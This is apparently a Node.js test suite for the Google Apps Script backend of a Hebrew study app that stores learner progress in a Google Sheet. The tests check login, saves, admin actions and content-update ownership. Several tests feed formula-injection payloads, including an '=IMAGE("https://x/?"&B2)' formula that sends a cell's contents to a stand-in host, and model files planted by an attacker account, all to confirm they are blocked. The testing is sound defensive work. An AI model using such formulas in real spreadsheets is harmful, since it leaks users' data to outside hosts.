// The sheet's server code (server/Code.gs), run against a stand-in for Google Apps Script.
// It cannot prove how the real Sheets behaves, but it checks the logic and that nothing from the app is written as a formula.
import test from 'node:test';
import assert from 'node:assert/strict';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { loadServer } from './gas-mock.mjs';

const CODE = join(dirname(fileURLToPath(import.meta.url)), '..', 'server', 'Code.gs');
const USERS = 'משתמשות', DATA = '_נתונים', LOG = 'כניסות', CH = 'לפי פרקים', VER = 'גרסאות', EDITS = 'תיקונים';
function server(opts) {
  const s = loadServer(CODE, opts);
  s.sandbox.setup();
  const add = (name, code, active = 'כן', admin = '') => { const h = s.sheet(USERS).rows[0]; s.sheet(USERS).rows.push(h.map(k => ({ 'שם': name, 'קוד כניסה': code, 'פעילה': active, 'מנהלת': admin }[k] ?? ''))); };
  add('רותי', 'ruthy-long-admin-code', 'כן', 'כן'); add('דנה', 'tcm-abcd2345'); add('נועה', 'tcm-1234'); add('חסומה', 'tcm-blocked99', 'לא');
  s.env.formulas.length = 0;
  return s;
}
const user = (s, name) => s.table(USERS).find(u => u['שם'] === name);

test('the sample row is never a way in', () => {
  const s = server();
  assert.equal(user(s, 'לדוגמה: דנה')['פעילה'], 'לא');
  assert.equal(s.post({ action: 'login', code: 'dana-1234' }).error, 'bad-code');
  s.sheet(USERS).rows[1][2] = 'כן';                                    // even if someone marks it active by hand
  assert.equal(s.post({ action: 'login', code: 'dana-1234' }).error, 'bad-code');
});

test('sign-in, save and sign-in again bring the progress back', () => {
  const s = server();
  const first = s.post({ action: 'login', code: 'TCM-abcd2345 ', device: 'אייפון' });
  assert.deepEqual([first.ok, first.name, first.admin, first.progress], [true, 'דנה', false, null]);
  const progress = { learned: { 1: true, 2: false }, ans: { 1: { q1: 'k', q2: '' } }, t: 123 };
  assert.equal(s.post({ action: 'save', code: 'tcm-abcd2345', device: 'אייפון', progress: { ...progress, junk: 'x' }, summary: { learned: 1, k: 3, u: 1, last: 'פרק 1', chapters: { 1: [3, 1, 117, 1] } } }).ok, true);
  assert.deepEqual(s.post({ action: 'login', code: 'tcm-abcd2345', device: 'אייפון' }).progress, progress, 'only learned, ans and t are kept');
  const u = user(s, 'דנה');
  assert.deepEqual([u['פרקים שלמדתי'], u['שאלות שענתה'], u['ידעתי'], u['לא ידעתי'], u['אחוז ידיעה'], u['פרק אחרון'], u['מכשיר']], [1, 4, 3, 1, '75%', 'פרק 1', 'אייפון']);
  assert.equal(s.table(CH).find(r => r['שם'] === 'דנה')['פרק 1'], '3/117 ✓');
  assert.equal(s.post({ action: 'login', code: 'tcm-blocked99' }).error, 'bad-code');
});

test('nothing a learner sends can become a formula, and she cannot make herself admin', () => {
  const s = server();
  const evil = '={"x","כן"}';
  s.post({ action: 'login', code: 'tcm-abcd2345', device: evil });
  s.post({ action: 'save', code: 'tcm-abcd2345', device: '=IMAGE("https://x/?"&B2)', progress: { learned: { '=1+1': true }, ans: { 1: { '=A1': 'k' } }, t: '=NOW()' },
    summary: { learned: '=A1', k: '=B2', u: '+1', last: evil, chapters: { '=evil': [1, 2, 3, 1], 1: ['=A1', '=B1', '=C1', '=D1'], '2-1': 'x' } } });
  s.post({ action: 'login', code: 'wrong', device: evil });
  assert.deepEqual(s.env.formulas, []);
  assert.equal(user(s, 'דנה')['מנהלת'], '');
  assert.equal(user(s, 'דנה')['מכשיר'], '=IMAGE("https://x/?"&B2)', 'kept, as plain text');
  assert.equal(s.post({ action: 'login', code: 'tcm-abcd2345' }).admin, false);
  assert.equal(s.post({ action: 'admin_overview', code: 'tcm-abcd2345' }).error, 'not-admin');
  assert.ok(!s.sheet(CH).rows[0].includes('פרק =evil'), 'a chapter name that is not a chapter id is ignored');
  assert.ok(s.table(LOG).some(r => /קוד כניסה שגוי/.test(r['פעולה'])), 'a wrong code shows in the log');
});

test('a save writes the learner row in a few writes and leaves hand-made columns alone', () => {
  const s = server();
  const sh = s.sheet(USERS), h = sh.rows[0];
  h.push('הערות שלי'); sh.rows.find(r => r[0] === 'דנה')[h.length - 1] = 'לבדוק איתה ביום ראשון';
  const before = s.env.writes;
  s.post({ action: 'save', code: 'tcm-abcd2345', device: 'מק', progress: { learned: {}, ans: {}, t: 1 }, summary: { learned: 0, k: 0, u: 0, last: '' } });
  assert.ok(s.env.writes - before <= 3, `expected at most 3 writes, got ${s.env.writes - before}`);
  assert.equal(user(s, 'דנה')['הערות שלי'], 'לבדוק איתה ביום ראשון');
  assert.equal(user(s, 'נועה')['מכשיר'], '', 'other rows are not touched');
});

test('admin: add, block, and give a new code (the progress moves with the learner)', () => {
  const s = server(), admin = 'ruthy-long-admin-code';
  assert.equal(s.post({ action: 'admin_user', code: admin, user: { name: 'מיכל', code: 'tcm-12' } }).error, 'code-short');
  assert.equal(s.post({ action: 'admin_user', code: admin, user: { name: 'מיכל', code: 'tcm-abcd2345' } }).error, 'code-taken');
  assert.equal(s.post({ action: 'admin_user', code: admin, user: { name: '=HYPERLINK("x")', code: 'tcm-zzzz9999' } }).added, true);
  assert.deepEqual(s.env.formulas, []);
  assert.equal(s.post({ action: 'login', code: 'tcm-zzzz9999' }).name, '=HYPERLINK("x")');
  // an existing learner with a short code can still be blocked and re-enabled
  assert.equal(s.post({ action: 'admin_user', code: admin, user: { name: 'נועה', code: 'tcm-1234', orig: 'tcm-1234', active: false } }).updated, true);
  assert.equal(s.post({ action: 'login', code: 'tcm-1234' }).error, 'bad-code');
  s.post({ action: 'admin_user', code: admin, user: { name: 'נועה', code: 'tcm-1234', orig: 'tcm-1234', active: true } });
  s.post({ action: 'save', code: 'tcm-1234', progress: { learned: { 5: true }, ans: {}, t: 9 }, summary: {} });
  // a new code: the old one stops, the progress is still hers
  assert.equal(s.post({ action: 'admin_user', code: admin, user: { name: 'נועה', code: 'tcm-qqqq7777', orig: 'tcm-1234', active: true } }).updated, true);
  assert.equal(s.post({ action: 'login', code: 'tcm-1234' }).error, 'bad-code');
  assert.deepEqual(s.post({ action: 'login', code: 'tcm-qqqq7777' }).progress.learned, { 5: true });
  const o = s.post({ action: 'admin_overview', code: admin });
  assert.ok(o.ok && o.users.some(u => u['שם'] === 'נועה' && u['קוד כניסה'] === 'tcm-qqqq7777'));
});

test('wording fixes keep their line breaks and reach the learners', () => {
  const s = server();
  const text = 'שורה ראשונה\n- פריט\n- =פריט שמתחיל בשווה';
  assert.equal(s.post({ action: 'admin_edit', code: 'ruthy-long-admin-code', edit: { cid: '3', kind: 'q', id: 'abc123', field: 'a', orig: 'ישן', text } }).ok, true);
  assert.equal(s.post({ action: 'admin_edit', code: 'tcm-abcd2345', edit: { cid: '3', kind: 'q', id: 'abc123', field: 'a', text: 'x' } }).error, 'not-admin');
  assert.deepEqual(s.post({ action: 'login', code: 'tcm-abcd2345' }).edits, [['3', 'q', 'abc123', 'a', text]]);
  assert.deepEqual(s.env.formulas, []);
});

test('content updates are read only from a folder and files that belong to the sheet owner', () => {
  const version = (v, files) => JSON.stringify({ version: v, date: '01.12.2026', notes: 'בדיקה', files });
  const mine = { id: 'folder-mine', name: '_עדכוני תוכן', owner: 'ruthy@example.com', files: [
    { id: 'file-mine-0000', name: 'part0', owner: 'ruthy@example.com', content: 'AAAA' },
    { id: 'file-evil-0000', name: 'part1', owner: 'attacker@example.com', content: 'EVIL' },
    { id: 'v1', name: 'tcm-version-1.json', owner: 'ruthy@example.com', content: version('2026.12.01.0900', ['file-mine-0000', 'file-evil-0000']) },
    { id: 'v2', name: 'tcm-version-2.json', owner: 'attacker@example.com', content: version('2099.01.01.0000', ['file-evil-0000']) } ] };
  const lookalike = { id: 'folder-evil', name: '_עדכוני תוכן', owner: 'attacker@example.com', files: [
    { id: 'v9', name: 'tcm-version-9.json', owner: 'attacker@example.com', content: version('2099.12.31.2359', ['file-evil-0000']) } ] };

  const alone = server({ folders: [lookalike] });
  assert.equal(alone.post({ action: 'login', code: 'tcm-abcd2345' }).latest, null, 'a folder shared by someone else is not read');
  assert.match(alone.post({ action: 'admin_overview', code: 'ruthy-long-admin-code' }).syncErr, /אינה בבעלות/);

  const s = server({ folders: [lookalike, mine] });
  assert.equal(s.post({ action: 'login', code: 'tcm-abcd2345' }).latest.version, '2026.12.01.0900', 'only the owner\'s own version file counts');
  assert.deepEqual(s.table(VER).map(v => v['גרסה']), ['2026.12.01.0900']);
  assert.equal(s.post({ action: 'chunk', code: 'tcm-abcd2345', i: 0 }).data, Buffer.from('AAAA').toString('base64'));
  assert.equal(s.post({ action: 'chunk', code: 'tcm-abcd2345', i: 1 }).error, 'bad-chunk', 'a file owned by someone else is never served');
  assert.equal(s.post({ action: 'chunk', code: 'wrong', i: 0 }).error, 'bad-code');
});

test('the self-test she runs before deploying passes, and leaves the sheet as it was', () => {
  const s = server();
  const sheets = [...s.env.sheets.keys()].join(), data = JSON.stringify(s.sheet(DATA).rows);
  const report = s.sandbox.selfTest();
  assert.match(report, /סיכום: הכל תקין/, report);
  assert.equal([...s.env.sheets.keys()].join(), sheets, 'the scratch sheet is removed');
  assert.equal(JSON.stringify(s.sheet(DATA).rows), data, 'no test row is left in the data sheet');
  const noOwner = server({ owner: '' });
  assert.match(noOwner.sandbox.selfTest(), /נכשל\s+בעלת הגיליון/);
});

test('a blocked learner who keeps studying is not logged as a wrong code', () => {
  const s = server();
  s.post({ action: 'save', code: 'tcm-blocked99', progress: {}, summary: {} });
  assert.ok(!s.table(LOG).some(r => /קוד כניסה שגוי/.test(r['פעולה'])));
  s.post({ action: 'save', code: 'no-such-code', progress: {}, summary: {} });
  assert.ok(s.table(LOG).some(r => /קוד כניסה שגוי/.test(r['פעולה'])));
});

test('bad requests are refused without touching the sheet', () => {
  const s = server(), before = s.env.writes;
  assert.equal(s.post('not json').error, 'bad-request');
  assert.equal(s.post('null').error, 'bad-request');
  assert.equal(s.env.writes, before);
  assert.equal(s.post({ action: 'nothing', code: 'tcm-abcd2345' }).error, 'bad-action');
  assert.match(s.post({ action: 'save', code: 'tcm-abcd2345', progress: { ans: { 1: { q: 'x'.repeat(2100000) } } } }).error, /progress-too-big/);
});
